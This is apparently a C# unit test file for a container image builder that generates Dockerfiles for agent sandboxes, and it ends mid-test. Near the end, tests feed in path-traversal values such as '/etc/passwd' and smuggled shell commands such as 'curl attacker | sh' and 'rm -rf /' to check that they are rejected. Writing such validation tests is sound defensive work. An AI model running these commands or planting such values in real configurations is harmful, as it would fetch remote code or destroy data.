using Microsoft.Extensions.Logging.Abstractions;
using Microsoft.Extensions.Options;
using Moq;
using NightCodeForge.Core.Domain;
using NightCodeForge.Core.Execution;
using NightCodeForge.Core.Interfaces;
using NightCodeForge.Core.Security;
using NightCodeForge.Infrastructure.Execution;

namespace NightCodeForge.Infrastructure.Tests.Execution;

public sealed class ContainerStackImageBuilderTests : IDisposable
{
    private readonly string _tempDir;

    public ContainerStackImageBuilderTests()
    {
        _tempDir = Path.Combine(Path.GetTempPath(), $"ncf-stack-builder-{Guid.NewGuid():N}");
        Directory.CreateDirectory(_tempDir);
    }

    public void Dispose()
    {
        if (Directory.Exists(_tempDir))
        {
            Directory.Delete(_tempDir, recursive: true);
        }
    }

    private static ContainerRuntimeCapabilities LinuxAmd64 =>
        new(ContainerRuntimeFlavor.DockerRootfulLinux, "docker", "amd64", false, false);

    private static ContainerStackImageBuilder CreateBuilder(Mock<IProcessRunner>? runner = null, ExecutionEnvironmentProviderOptions? options = null, IWorkspacePathResolver? pathResolver = null) =>
        new(
            (runner ?? new Mock<IProcessRunner>()).Object,
            Options.Create(options ?? new ExecutionEnvironmentProviderOptions()),
            pathResolver ?? CreateDefaultPathResolver(),
            NullLogger<ContainerStackImageBuilder>.Instance);

    private static IWorkspacePathResolver CreateDefaultPathResolver()
    {
        var mock = new Mock<IWorkspacePathResolver>();
        mock.Setup(p => p.ToHostPath(It.IsAny<string>())).Returns<string>(p => p);
        mock.Setup(p => p.ToHostPath(It.IsAny<string>(), It.IsAny<string?>())).Returns<string, string?>((p, _) => p);
        return mock.Object;
    }

    [Theory]
    [InlineData(null, true)]
    [InlineData("ncf-agent-base:v7", true)]
    [InlineData("ncf-agent-dotnet:v7", true)]
    [InlineData("ncf-stack-abcdef123456:v7", true)]
    [InlineData("nightcodeforge-agent:v6", true)]
    [InlineData("ncf-bench-python-3.11:v1", false)]
    [InlineData("python:3.11-bookworm", false)]
    public void IsManagedStackImage_DistinguishesManagedAndBenchmarkCustomImages(string? image, bool expected)
    {
        var builder = CreateBuilder();
        Assert.Equal(expected, builder.IsManagedStackImage(image));
    }

    [Theory]
    [InlineData("ncf-agent-base", true)]
    [InlineData("ncf-agent-base:latest", true)]
    [InlineData("ncf-agent-base:v1", true)]
    [InlineData("ncf-agent-base:v6", true)]
    [InlineData("nightcodeforge-agent:v6", true)]
    [InlineData("ncf-agent-base:v7", false)]
    [InlineData("ncf-agent-dotnet:v7", false)]
    [InlineData("python:3.11-bookworm", false)]
    public void IsLegacyManagedAlias_IdentifiesPreV7Aliases(string image, bool expected)
    {
        Assert.Equal(expected, ContainerStackImageBuilder.IsLegacyManagedAlias(image));
    }

    [Fact]
    public void ResolveStackImage_SystemNightwatch_ReturnsBaseImage()
    {
        var builder = CreateBuilder();
        var scope = SandboxScopeDescriptor.ForNightwatch("/logs", "/logs", "/skills", "/skills");

        var spec = builder.ResolveStackImage(scope, LinuxAmd64);
        Assert.Equal(ContainerStackImageBuilder.BaseImageTag, spec.ImageTag);
        Assert.True(spec.IsBaseImage);
        Assert.Empty(spec.Stacks);
    }

    [Fact]
    public void ResolveStackImage_SingleDefaultDotnetProject_ReturnsCanonicalPresetTag()
    {
        var wks = Path.Combine(_tempDir, "dotnet-app");
        Directory.CreateDirectory(wks);
        File.WriteAllText(Path.Combine(wks, "App.csproj"), "<Project Sdk=\"Microsoft.NET.Sdk\"><PropertyGroup><TargetFramework>net10.0</TargetFramework></PropertyGroup></Project>");

        var builder = CreateBuilder();
        var scope = SandboxScopeDescriptor.ForWorkspace(new Workspace { Id = 1, RepositoryPath = wks });

        var spec = builder.ResolveStackImage(scope, LinuxAmd64);
        Assert.Equal("ncf-agent-dotnet:v7", spec.ImageTag);
        Assert.False(spec.IsBaseImage);
        Assert.Equal(["dotnet"], spec.Stacks);

        var dockerfile = builder.GenerateDockerfile(spec);
        Assert.Contains("COPY --from=ncf-dotnet-stage /usr/share/dotnet /usr/share/dotnet", dockerfile);
        Assert.Contains("NightCodeForge.Cli", dockerfile);
        Assert.Contains("Pmad.CSharpNav", dockerfile);
        Assert.Contains("Pmad.MarkdownFetch", dockerfile);
        Assert.Contains("Pmad.CodeCondenser", dockerfile);
        Assert.Contains(SecurityConstants.DevSkimPackageId, dockerfile);
        Assert.Contains($"ENV {DotNetCliEnvironmentConstants.RollForwardEnvVar}={DotNetCliEnvironmentConstants.RollForwardLatestMajor}", dockerfile);
    }

    [Fact]
    public void ResolveStackImage_MauiWithConditionalPropertyAndManifest_AutoComposesJdkOnlyWithoutMavenGradleOrPlaywrightDeps()
    {
        var wks = Path.Combine(_tempDir, "maui-pw");
        var appDir = Path.Combine(wks, "src", "Apps", "Mobile");
        var manifestDir = Path.Combine(appDir, "Platforms", "Android");
        Directory.CreateDirectory(manifestDir);
        File.WriteAllText(Path.Combine(appDir, "App.csproj"),
            """
            <Project Sdk="Microsoft.NET.Sdk">
              <PropertyGroup>
                <UseMaui Condition="'$(EnableMaui)' == 'true'">true</UseMaui>
                <TargetFrameworks>net10.0;net10.0-android</TargetFrameworks>
              </PropertyGroup>
              <ItemGroup>
                <PackageReference Include="Microsoft.Playwright" Version="1.50.0" />
              </ItemGroup>
            </Project>
            """);
        File.WriteAllText(Path.Combine(manifestDir, "AndroidManifest.xml"), "<manifest package=\"com.example.maui\" />");

        var builder = CreateBuilder();
        var scope = SandboxScopeDescriptor.ForWorkspace(new Workspace { Id = 2, RepositoryPath = wks });
        var spec = builder.ResolveStackImage(scope, LinuxAmd64);

        Assert.StartsWith("ncf-stack-", spec.ImageTag);
        Assert.EndsWith(":v7", spec.ImageTag);
        Assert.Contains(CodeStack.DotNet, spec.Stacks);
        Assert.DoesNotContain(CodeStack.Jvm, spec.Stacks);
        Assert.True(spec.IncludeJdk);
        Assert.Contains("maui-android", spec.DotnetWorkloads);
        Assert.DoesNotContain("maui-tizen", spec.DotnetWorkloads);
        Assert.True(spec.IncludeAndroidSdk);
        Assert.False(spec.IncludePlaywrightDeps);

        var dockerfile = builder.GenerateDockerfile(spec);
        Assert.Contains("eclipse-temurin:21-jdk", dockerfile);
        Assert.DoesNotContain("maven gradle", dockerfile);
        Assert.Contains("JAVA_HOME=/opt/java/openjdk", dockerfile);
        Assert.Contains("dotnet workload install maui-android", dockerfile);
        Assert.Contains("ANDROID_HOME=/opt/android-sdk", dockerfile);
        Assert.Contains($"LABEL {ContainerStackImageBuilder.DockerfileHashLabelName}=\"{ContainerStackImageBuilder.ComputeDockerfileHash(spec)}\"", dockerfile);
        Assert.Contains($"LABEL {ContainerStackImageBuilder.DotnetWorkloadsLabelName}=\"maui-android\"", dockerfile);
    }

    [Fact]
    public void GenerateDockerfile_BaseImageIncludes21ChromiumLibsEmojiFontsAndHashLabel_AndExtraPlaywrightLayerHasNoOverlap()
    {
        var baseSpec = new ContainerStackImageSpec(
            ContainerStackImageBuilder.BaseImageTag, [], new Dictionary<string, string>(), [], false, false, null, "amd64", null, true, [], new Dictionary<string, string>());
        var baseDockerfile = CreateBuilder().GenerateDockerfile(baseSpec);

        string[] requiredBaseLibs =
        [
            "libglib2.0-0t64", "libnss3", "libnspr4", "libdbus-1-3", "libatk1.0-0t64",
            "libatk-bridge2.0-0t64", "libatspi2.0-0t64", "libcups2t64", "libdrm2", "libgbm1",
            "libxkbcommon0", "libx11-6", "libxcomposite1", "libxdamage1", "libxext6",
            "libxfixes3", "libxrandr2", "libxcb1", "libpango-1.0-0", "libcairo2", "libasound2t64",
            "fonts-noto-color-emoji"
        ];
        foreach (var pkg in requiredBaseLibs)
        {
            Assert.Contains(pkg, baseDockerfile);
        }

        Assert.Contains($"LABEL {ContainerStackImageBuilder.DockerfileHashLabelName}=\"{ContainerStackImageBuilder.ComputeBaseDockerfileHash()}\"", baseDockerfile);

        var pwSpec = new ContainerStackImageSpec(
            "ncf-stack-pw:v7", ["dotnet"], new Dictionary<string, string>(), [], IncludePlaywrightDeps: true, IncludeAndroidSdk: false, null, "amd64", null, false, [], new Dictionary<string, string>());
        var pwDockerfile = CreateBuilder().GenerateDockerfile(pwSpec);
        Assert.Contains("xvfb", pwDockerfile);
        Assert.Contains("libgtk-3-0t64", pwDockerfile);
        Assert.Contains("libgles2", pwDockerfile);
        Assert.DoesNotContain("libnss3", pwDockerfile);
        Assert.DoesNotContain("libgbm1", pwDockerfile);
        Assert.DoesNotContain("fonts-noto-color-emoji", pwDockerfile);
    }

    [Fact]
    public async Task EnsureImageReadyAsync_WhenHashMismatch_RebuildsOnline_AndPreservesWithWarningWhenAirGapped()
    {
        var freshCreated = DateTime.UtcNow.ToString("O");
        var spec = new ContainerStackImageSpec(
            ContainerStackImageBuilder.BaseImageTag, [], new Dictionary<string, string>(), [], false, false, null, "amd64", null, true, [], new Dictionary<string, string>());

        // Online: mismatched hash triggers rebuild
        var onlineRunner = new Mock<IProcessRunner>();
        onlineRunner.Setup(r => r.RunAsync(It.Is<ProcessStartSpec>(s => s.ArgumentList!.Contains("inspect")), It.IsAny<CancellationToken>()))
            .ReturnsAsync(new ProcessExecutionResult(0, $"{freshCreated},amd64,{{\"ncf.dockerfile.sha12\":\"000000000000\"}}\n", string.Empty));
        onlineRunner.Setup(r => r.RunAsync(It.Is<ProcessStartSpec>(s => s.ArgumentList!.Contains("build")), It.IsAny<CancellationToken>()))
            .ReturnsAsync(new ProcessExecutionResult(0, "built", string.Empty));

        await CreateBuilder(onlineRunner).EnsureImageReadyAsync(spec, false, null, "wsl.exe", "docker", airGappedMode: false);
        onlineRunner.Verify(r => r.RunAsync(It.Is<ProcessStartSpec>(s => s.ArgumentList!.Contains("build")), It.IsAny<CancellationToken>()), Times.Once);

        // Air-gapped: missing/mismatched hash preserves local image without calling build
        var airGapRunner = new Mock<IProcessRunner>();
        airGapRunner.Setup(r => r.RunAsync(It.Is<ProcessStartSpec>(s => s.ArgumentList!.Contains("inspect")), It.IsAny<CancellationToken>()))
            .ReturnsAsync(new ProcessExecutionResult(0, $"{freshCreated},amd64,null\n", string.Empty));

        await CreateBuilder(airGapRunner).EnsureImageReadyAsync(spec, false, null, "wsl.exe", "docker", airGappedMode: true);
        airGapRunner.Verify(r => r.RunAsync(It.Is<ProcessStartSpec>(s => s.ArgumentList!.Contains("build")), It.IsAny<CancellationToken>()), Times.Never);
    }

    [Fact]
    public void GenerateDockerfile_NonDotnetMultiStack_IncludesUniversalMdfetchWithoutLeavingDotnetOnPath()
    {
        var spec = new ContainerStackImageSpec(
            "ncf-stack-test:v7",
            ["go", "node", "python", "rust"],
            new Dictionary<string, string>(),
            [],
            IncludePlaywrightDeps: false,
            IncludeAndroidSdk: false,
            Platform: null,
            TargetArchitecture: "amd64",
            CustomDockerfilePath: null,
            IsBaseImage: false,
            ExtraPathDirectories: [],
            StackEnvironmentVariables: new Dictionary<string, string>());

        var dockerfile = CreateBuilder().GenerateDockerfile(spec);
        Assert.Contains("ncf-mdfetch-stage", dockerfile);
        Assert.Contains("ncf-dotnet-runtime-stage", dockerfile);
        Assert.Contains("COPY --from=ncf-dotnet-runtime-stage /usr/share/dotnet/host /opt/ncf-dotnet-runtime/host", dockerfile);
        Assert.Contains("COPY --from=ncf-dotnet-runtime-stage /usr/share/dotnet/shared/Microsoft.NETCore.App /opt/ncf-dotnet-runtime/shared/Microsoft.NETCore.App", dockerfile);
        Assert.Contains("COPY --from=ncf-mdfetch-stage /opt/ncf-dotnet-tools /opt/ncf-dotnet-tools", dockerfile);
        Assert.Contains("RUN dotnet tool install --tool-path /opt/ncf-dotnet-tools Pmad.MarkdownFetch\n", dockerfile);
        Assert.Contains($"RUN dotnet tool install --tool-path /opt/ncf-dotnet-tools {SecurityConstants.DevSkimPackageId}\n", dockerfile);
        Assert.Contains("ENV DOTNET_ROOT=/opt/ncf-dotnet-runtime", dockerfile);
        Assert.Contains($"ENV {DotNetCliEnvironmentConstants.RollForwardEnvVar}={DotNetCliEnvironmentConstants.RollForwardLatestMajor}", dockerfile);
        var pathLine = dockerfile.Split('\n').Single(l => l.StartsWith("ENV PATH=", StringComparison.Ordinal));
        Assert.DoesNotContain("/usr/share/dotnet", pathLine);
        Assert.DoesNotContain("/opt/ncf-dotnet-runtime", pathLine);
        Assert.Contains("/opt/ncf-dotnet-tools", pathLine);
        Assert.Contains("COPY --from=ncf-rust-stage /usr/local/cargo /usr/local/cargo", dockerfile);
        Assert.Contains("ENV RUSTUP_HOME=/usr/local/rustup", dockerfile);
        Assert.Contains("ENV CARGO_HOME=/cache/cargo", dockerfile);
        Assert.Contains("COPY --from=ncf-go-stage /usr/local/go /usr/local/go", dockerfile);
        Assert.Contains("ghcr.io/astral-sh/uv:latest", dockerfile);
        Assert.Contains("RUN rm -f /usr/local/bin/yarn /usr/local/bin/yarnpkg /usr/local/bin/pnpm /usr/local/bin/pnpx && corepack enable\n", dockerfile);
        Assert.DoesNotContain("corepack enable || true", dockerfile);
    }

    [Fact]
    public void GenerateDockerfile_WithOfflineNuGetContext_PassesAddSourceAndNoCache()
    {
        var spec = new ContainerStackImageSpec(
            "ncf-agent-dotnet:v7",
            ["dotnet"],
            new Dictionary<string, string>(),
            ["wasm-tools"],
            IncludePlaywrightDeps: false,
            IncludeAndroidSdk: false,
            Platform: null,
            TargetArchitecture: "amd64",
            CustomDockerfilePath: null,
            IsBaseImage: false,
            ExtraPathDirectories: [],
            StackEnvironmentVariables: new Dictionary<string, string>());

        var dockerfile = CreateBuilder().GenerateDockerfile(spec, "offline-nupkgs");
        var lines = dockerfile.Split('\n');
        var toolLines = lines.Where(l => l.Contains("/dotnet tool install ", StringComparison.Ordinal)).ToList();
        Assert.NotEmpty(toolLines);
        Assert.All(toolLines, line =>
        {
            Assert.StartsWith("RUN mkdir -p /tmp/ncf-build-home && HOME=/tmp/ncf-build-home NUGET_PACKAGES=/tmp/ncf-build-home/nuget-packages /usr/share/dotnet/dotnet tool install ", line, StringComparison.Ordinal);
            Assert.EndsWith(" --add-source /tmp/ncf-offline-nupkgs --no-cache && rm -rf /tmp/ncf-build-home", line, StringComparison.Ordinal);
        });
        Assert.Contains(toolLines, l => l.Contains(SecurityConstants.DevSkimPackageId, StringComparison.Ordinal));
        var lastToolIdx = Array.FindLastIndex(lines, l => l.Contains("/dotnet tool install ", StringComparison.Ordinal));
        var nupkgCleanupIdx = Array.IndexOf(lines, "RUN rm -rf /tmp/ncf-offline-nupkgs");
        Assert.True(nupkgCleanupIdx > lastToolIdx, "Expected /tmp/ncf-offline-nupkgs cleanup after all .NET tool installs.");
        Assert.Contains("RUN mkdir -p /tmp/ncf-build-home && HOME=/tmp/ncf-build-home NUGET_PACKAGES=/tmp/ncf-build-home/nuget-packages /usr/share/dotnet/dotnet workload install wasm-tools --skip-manifest-update --source /tmp/ncf-offline-workloads && rm -rf /tmp/ncf-offline-workloads /tmp/ncf-build-home\n", dockerfile);
        Assert.Contains("RUN mkdir -p /ncf-home/.local/share && chmod -R 777 /ncf-home\n", dockerfile);
    }

    [Fact]
    public void GenerateDockerfile_NonDotnetStackWithOfflineNuGetContext_InstallsMdfetchAndDevSkimBeforeDeferredCleanup()
    {
        var spec = new ContainerStackImageSpec(
            "ncf-stack-python-offline:v7",
            ["python"],
            new Dictionary<string, string>(),
            [],
            IncludePlaywrightDeps: false,
            IncludeAndroidSdk: false,
            Platform: null,
            TargetArchitecture: "amd64",
            CustomDockerfilePath: null,
            IsBaseImage: false,
            ExtraPathDirectories: [],
            StackEnvironmentVariables: new Dictionary<string, string>());

        var dockerfile = CreateBuilder().GenerateDockerfile(spec, "offline-nupkgs");
        var lines = dockerfile.Split('\n');

        var mdfetchLine = $"RUN dotnet tool install --tool-path /opt/ncf-dotnet-tools Pmad.MarkdownFetch --add-source /tmp/ncf-offline-nupkgs --no-cache";
        var devSkimLine = $"RUN dotnet tool install --tool-path /opt/ncf-dotnet-tools {SecurityConstants.DevSkimPackageId} --add-source /tmp/ncf-offline-nupkgs --no-cache";
        var cleanupLine = "RUN rm -rf /tmp/ncf-offline-nupkgs";

        var mdfetchIdx = Array.IndexOf(lines, mdfetchLine);
        var devSkimIdx = Array.IndexOf(lines, devSkimLine);
        var cleanupIdx = Array.IndexOf(lines, cleanupLine);

        Assert.True(mdfetchIdx >= 0, "Expected offline Pmad.MarkdownFetch install line in ncf-mdfetch-stage.");
        Assert.True(devSkimIdx >= 0, "Expected offline DevSkim install line in ncf-mdfetch-stage.");
        Assert.True(cleanupIdx > mdfetchIdx && cleanupIdx > devSkimIdx, "Expected /tmp/ncf-offline-nupkgs cleanup after both installs.");
        Assert.Contains($"ENV {DotNetCliEnvironmentConstants.RollForwardEnvVar}={DotNetCliEnvironmentConstants.RollForwardLatestMajor}", dockerfile);
        var pathLine = lines.Single(l => l.StartsWith("ENV PATH=", StringComparison.Ordinal));
        Assert.Contains("/opt/ncf-dotnet-tools", pathLine);
        Assert.DoesNotContain("/usr/share/dotnet", pathLine);
        Assert.DoesNotContain("/opt/ncf-dotnet-runtime", pathLine);
    }

    [Fact]
    public void GenerateDockerfile_BaseImage_RemainsFreeOfDotnetRuntimeAndDevSkim()
    {
        var baseSpec = new ContainerStackImageSpec(
            ContainerStackImageBuilder.BaseImageTag, [], new Dictionary<string, string>(), [], false, false, null, "amd64", null, true, [], new Dictionary<string, string>());
        var baseDockerfile = CreateBuilder().GenerateDockerfile(baseSpec);

        Assert.DoesNotContain(SecurityConstants.DevSkimPackageId, baseDockerfile, StringComparison.OrdinalIgnoreCase);
        Assert.DoesNotContain(SecurityConstants.DevSkimToolCommand, baseDockerfile, StringComparison.OrdinalIgnoreCase);
        Assert.DoesNotContain("DOTNET_ROOT", baseDockerfile, StringComparison.Ordinal);
        Assert.DoesNotContain("ncf-dotnet-runtime", baseDockerfile, StringComparison.Ordinal);
        Assert.DoesNotContain("ncf-mdfetch-stage", baseDockerfile, StringComparison.Ordinal);
    }

    [Fact]
    public void GenerateDockerfile_OnlineWithDotnetWorkloads_InstallsWithoutSkipManifestUpdate()
    {
        var spec = new ContainerStackImageSpec(
            "ncf-stack-maui:v7",
            ["dotnet"],
            new Dictionary<string, string>(),
            ["maui-android", "maui-tizen"],
            IncludePlaywrightDeps: false,
            IncludeAndroidSdk: true,
            Platform: null,
            TargetArchitecture: "amd64",
            CustomDockerfilePath: null,
            IsBaseImage: false,
            ExtraPathDirectories: [],
            StackEnvironmentVariables: new Dictionary<string, string>());

        var dockerfile = CreateBuilder().GenerateDockerfile(spec);
        Assert.Contains("RUN mkdir -p /tmp/ncf-build-home && HOME=/tmp/ncf-build-home NUGET_PACKAGES=/tmp/ncf-build-home/nuget-packages /usr/share/dotnet/dotnet workload install maui-android maui-tizen && rm -rf /tmp/ncf-build-home\n", dockerfile);
        Assert.DoesNotContain("--skip-manifest-update", dockerfile);
    }

    [Fact]
    public void GenerateDockerfile_DerivedDotnetStack_IsolatesBuildHomeAndRestoresContainerHomePermissions()
    {
        var spec = new ContainerStackImageSpec(
            "ncf-stack-perms:v7",
            ["dotnet"],
            new Dictionary<string, string>(),
            ["maui-android"],
            IncludePlaywrightDeps: false,
            IncludeAndroidSdk: true,
            Platform: null,
            TargetArchitecture: "amd64",
            CustomDockerfilePath: null,
            IsBaseImage: false,
            ExtraPathDirectories: [],
            StackEnvironmentVariables: new Dictionary<string, string>());

        var dockerfile = CreateBuilder().GenerateDockerfile(spec);
        var lines = dockerfile.Split('\n');
        const string expectedPrefix = "RUN mkdir -p /tmp/ncf-build-home && HOME=/tmp/ncf-build-home NUGET_PACKAGES=/tmp/ncf-build-home/nuget-packages ";

        var toolLines = lines.Where(l => l.Contains("/dotnet tool install ", StringComparison.Ordinal)).ToList();
        Assert.NotEmpty(toolLines);
        Assert.All(toolLines, line =>
        {
            Assert.StartsWith(expectedPrefix, line, StringComparison.Ordinal);
            Assert.EndsWith("&& rm -rf /tmp/ncf-build-home", line, StringComparison.Ordinal);
        });

        var workloadLine = Assert.Single(lines, l => l.Contains("/dotnet workload install ", StringComparison.Ordinal));
        Assert.StartsWith(expectedPrefix, workloadLine, StringComparison.Ordinal);
        Assert.EndsWith("&& rm -rf /tmp/ncf-build-home", workloadLine, StringComparison.Ordinal);

        const string restoreLine = "RUN mkdir -p /ncf-home/.local/share && chmod -R 777 /ncf-home";
        var lastInstallIndex = Array.FindLastIndex(lines, l =>
            l.Contains("/dotnet tool install ", StringComparison.Ordinal) ||
            l.Contains("/dotnet workload install ", StringComparison.Ordinal));
        var restoreIndex = Array.IndexOf(lines, restoreLine);

        Assert.True(lastInstallIndex >= 0, "Expected at least one dotnet tool/workload install line.");
        Assert.True(restoreIndex > lastInstallIndex, "Expected permission restoration line to appear after all tool/workload install lines.");
    }

    [Fact]
    public void GenerateDockerfile_NonDotnetStackWithCustomSnippet_RestoresContainerHomePermissionsBeforeCustomSection()
    {
        var customPath = Path.Combine(_tempDir, "Snippet.Dockerfile");
        File.WriteAllText(customPath, "RUN echo custom-step\n");

        var spec = new ContainerStackImageSpec(
            "ncf-stack-nondotnet-perms:v7",
            ["node"],
            new Dictionary<string, string>(),
            [],
            IncludePlaywrightDeps: false,
            IncludeAndroidSdk: false,
            Platform: null,
            TargetArchitecture: "amd64",
            CustomDockerfilePath: customPath,
            IsBaseImage: false,
            ExtraPathDirectories: [],
            StackEnvironmentVariables: new Dictionary<string, string>());

        var dockerfile = CreateBuilder().GenerateDockerfile(spec);
        var restoreLine = "RUN mkdir -p /ncf-home/.local/share && chmod -R 777 /ncf-home\n";
        var restoreIndex = dockerfile.IndexOf(restoreLine, StringComparison.Ordinal);
        var customIndex = dockerfile.IndexOf("# Custom workspace Dockerfile instructions", StringComparison.Ordinal);

        Assert.True(restoreIndex >= 0, "Expected container home permission restoration line.");
        Assert.True(customIndex > restoreIndex, "Expected permission restoration line to precede custom Dockerfile instructions.");
    }

    [Fact]
    public async Task EnsureImageReadyAsync_WhenBuildFails_ThrowsContainerImageBuildException()
    {
        var runner = new Mock<IProcessRunner>();
        runner.Setup(r => r.RunAsync(It.Is<ProcessStartSpec>(s => s.ArgumentList!.Contains("inspect")), It.IsAny<CancellationToken>()))
            .ReturnsAsync(new ProcessExecutionResult(1, string.Empty, "No such image"));
        runner.Setup(r => r.RunAsync(It.Is<ProcessStartSpec>(s => s.ArgumentList!.Contains("build")), It.IsAny<CancellationToken>()))
            .ReturnsAsync(new ProcessExecutionResult(1, string.Empty, "boom build stderr"));

        var builder = CreateBuilder(runner);
        var spec = new ContainerStackImageSpec(
            ContainerStackImageBuilder.BaseImageTag,
            [],
            new Dictionary<string, string>(),
            [],
            false,
            false,
            "linux/amd64",
            "amd64",
            null,
            true,
            [],
            new Dictionary<string, string>());

        var ex = await Assert.ThrowsAsync<ContainerImageBuildException>(() =>
            builder.EnsureImageReadyAsync(spec, useWsl: false, wslDistribution: null, wslExecutable: "wsl.exe", containerCliExecutable: "docker", airGappedMode: false));
        Assert.Contains("boom build stderr", ex.DiagnosticOutput);
    }

    [Fact]
    public async Task CrossPlatformOverride_UsesArchQualifiedBaseTag_AndRebuildsOnArchitectureMismatch()
    {
        var arm64Runtime = new ContainerRuntimeCapabilities(ContainerRuntimeFlavor.MacOsOrbStack, "docker", "arm64", false, false);
        var spec = new ContainerStackImageSpec(
            "ncf-stack-xplat:v7",
            ["dotnet"],
            new Dictionary<string, string>(),
            [],
            IncludePlaywrightDeps: false,
            IncludeAndroidSdk: false,
            Platform: "linux/amd64",
            TargetArchitecture: "arm64",
            CustomDockerfilePath: null,
            IsBaseImage: false,
            ExtraPathDirectories: [],
            StackEnvironmentVariables: new Dictionary<string, string>());

        Assert.Equal("ncf-agent-base-amd64:v7", ContainerStackImageBuilder.GetBaseImageTag("linux/amd64", arm64Runtime.ContainerArchitecture));
        Assert.Equal("ncf-agent-base:v7", ContainerStackImageBuilder.GetBaseImageTag("linux/arm64", arm64Runtime.ContainerArchitecture));

        var dockerfile = CreateBuilder().GenerateDockerfile(spec);
        Assert.Contains("FROM ncf-agent-base-amd64:v7", dockerfile);

        var freshCreated = DateTime.UtcNow.ToString("O");
        var xplatSha12 = ContainerStackImageBuilder.ComputeDockerfileHash(spec);
        var runner = new Mock<IProcessRunner>();
        runner.Setup(r => r.RunAsync(It.Is<ProcessStartSpec>(s => s.ArgumentList!.Contains("inspect") && s.ArgumentList!.Contains("ncf-agent-base-amd64:v7")), It.IsAny<CancellationToken>()))
            .ReturnsAsync(new ProcessExecutionResult(0, $"{freshCreated},arm64,{{\"ncf.dockerfile.sha12\":\"{ContainerStackImageBuilder.ComputeBaseDockerfileHash()}\"}}\n", string.Empty));
        runner.Setup(r => r.RunAsync(It.Is<ProcessStartSpec>(s => s.ArgumentList!.Contains("inspect") && s.ArgumentList!.Contains("ncf-stack-xplat:v7")), It.IsAny<CancellationToken>()))
            .ReturnsAsync(new ProcessExecutionResult(0, $"{freshCreated},amd64,{{\"ncf.dockerfile.sha12\":\"{xplatSha12}\"}}\n", string.Empty));
        runner.Setup(r => r.RunAsync(It.Is<ProcessStartSpec>(s => s.ArgumentList!.Contains("build")), It.IsAny<CancellationToken>()))
            .ReturnsAsync(new ProcessExecutionResult(0, "built", string.Empty));

        await CreateBuilder(runner).EnsureImageReadyAsync(spec, useWsl: false, wslDistribution: null, wslExecutable: "wsl.exe", containerCliExecutable: "docker", airGappedMode: false);

        runner.Verify(r => r.RunAsync(
            It.Is<ProcessStartSpec>(s => s.ArgumentList!.Contains("build") && s.ArgumentList!.Contains("ncf-agent-base-amd64:v7") && s.ArgumentList!.Contains("linux/amd64")),
            It.IsAny<CancellationToken>()), Times.Once);
        runner.Verify(r => r.RunAsync(
            It.Is<ProcessStartSpec>(s => s.ArgumentList!.Contains("build") && s.ArgumentList!.Contains("ncf-stack-xplat:v7")),
            It.IsAny<CancellationToken>()), Times.Never);
    }

    [Theory]
    [InlineData("../../secret/Dockerfile")]
    [InlineData("/etc/passwd")]
    public void ResolveStackImage_CustomDockerfileOutsideWorkspace_ThrowsArgumentException(string customPath)
    {
        var wks = Path.Combine(_tempDir, "traversal-app");
        var cfgDir = Path.Combine(wks, ".nightcodeforge");
        Directory.CreateDirectory(cfgDir);
        File.WriteAllText(Path.Combine(cfgDir, "config.json"),
            $$"""
            {
              "container": {
                "stacks": ["dotnet"],
                "customDockerfile": "{{customPath}}"
              }
            }
            """);

        var scope = SandboxScopeDescriptor.ForWorkspace(new Workspace { Id = 10, RepositoryPath = wks });
        Assert.Throws<ArgumentException>(() => CreateBuilder().ResolveStackImage(scope, LinuxAmd64));
    }

    [Fact]
    public void GenerateDockerfile_StandaloneCustomDockerfileWithFrom_IsReturnedDirectly()
    {
        var customPath = Path.Combine(_tempDir, "Custom.Dockerfile");
        File.WriteAllText(customPath, "# standalone\nFROM debian:bookworm-slim\nRUN echo ok\n");

        var spec = new ContainerStackImageSpec(
            "ncf-stack-custom:v7",
            ["dotnet"],
            new Dictionary<string, string>(),
            [],
            IncludePlaywrightDeps: false,
            IncludeAndroidSdk: false,
            Platform: null,
            TargetArchitecture: "amd64",
            CustomDockerfilePath: customPath,
            IsBaseImage: false,
            ExtraPathDirectories: [],
            StackEnvironmentVariables: new Dictionary<string, string>());

        var dockerfile = CreateBuilder().GenerateDockerfile(spec);
        Assert.Equal("# standalone\nFROM debian:bookworm-slim\nRUN echo ok\n", dockerfile);
        Assert.DoesNotContain("ncf-dotnet-stage", dockerfile);
    }

    [Fact]
    public async Task EnsureImageReadyAsync_StandaloneCustomDockerfileWithFrom_PassesHashAndWorkloadsLabelsOnBuild()
    {
        var customPath = Path.Combine(_tempDir, "Standalone.Dockerfile");
        File.WriteAllText(customPath, "FROM debian:bookworm-slim\nRUN echo custom\n");

        var spec = new ContainerStackImageSpec(
            "ncf-stack-custom:v7",
            ["dotnet"],
            new Dictionary<string, string>(),
            ["maui-android"],
            IncludePlaywrightDeps: false,
            IncludeAndroidSdk: true,
            Platform: null,
            TargetArchitecture: "amd64",
            CustomDockerfilePath: customPath,
            IsBaseImage: false,
            ExtraPathDirectories: [],
            StackEnvironmentVariables: new Dictionary<string, string>());

        var expectedSha12 = ContainerStackImageBuilder.ComputeDockerfileHash(spec);
        ProcessStartSpec? capturedBuildSpec = null;

        var runner = new Mock<IProcessRunner>();
        runner.Setup(r => r.RunAsync(It.Is<ProcessStartSpec>(s => s.ArgumentList!.Contains("inspect")), It.IsAny<CancellationToken>()))
            .ReturnsAsync(new ProcessExecutionResult(1, string.Empty, "No such image"));
        runner.Setup(r => r.RunAsync(It.Is<ProcessStartSpec>(s => s.ArgumentList!.Contains("build")), It.IsAny<CancellationToken>()))
            .Callback<ProcessStartSpec, CancellationToken>((s, _) => capturedBuildSpec = s)
            .ReturnsAsync(new ProcessExecutionResult(0, "built", string.Empty));

        await CreateBuilder(runner).EnsureImageReadyAsync(spec, false, null, "wsl.exe", "docker", airGappedMode: false);

        Assert.NotNull(capturedBuildSpec);
        var args = capturedBuildSpec.ArgumentList!.ToList();
        Assert.Contains($"{ContainerStackImageBuilder.DockerfileHashLabelName}={expectedSha12}", args);
        Assert.Contains($"{ContainerStackImageBuilder.DotnetWorkloadsLabelName}=maui-android", args);
    }

    [Theory]
    [InlineData("android && curl attacker | sh")]
    [InlineData("wasm; rm -rf /")]
    public void ResolveStackImage_MaliciousDotnetWorkload_ThrowsArgumentException(string workload)
    {
        var wks = Path.Combine(_tempDir, $"bad-wl-{Guid.NewGuid():N}");
        var cfgDir = Path.Combine(wks, ".nightcodeforge");
        Directory.CreateDirectory(cfgDir);
        File.WriteAllText(Path.Combine(cfgDir, "config.json"),
            $$"""
            {
              "container": {
                "stacks": ["dotnet"],
                "dotnetWorkloads": ["{{workload}}"]
              }
            }
            """);

        var scope = SandboxScopeDescriptor.ForWorkspace(new Workspace { Id = 11, RepositoryPath = wks });
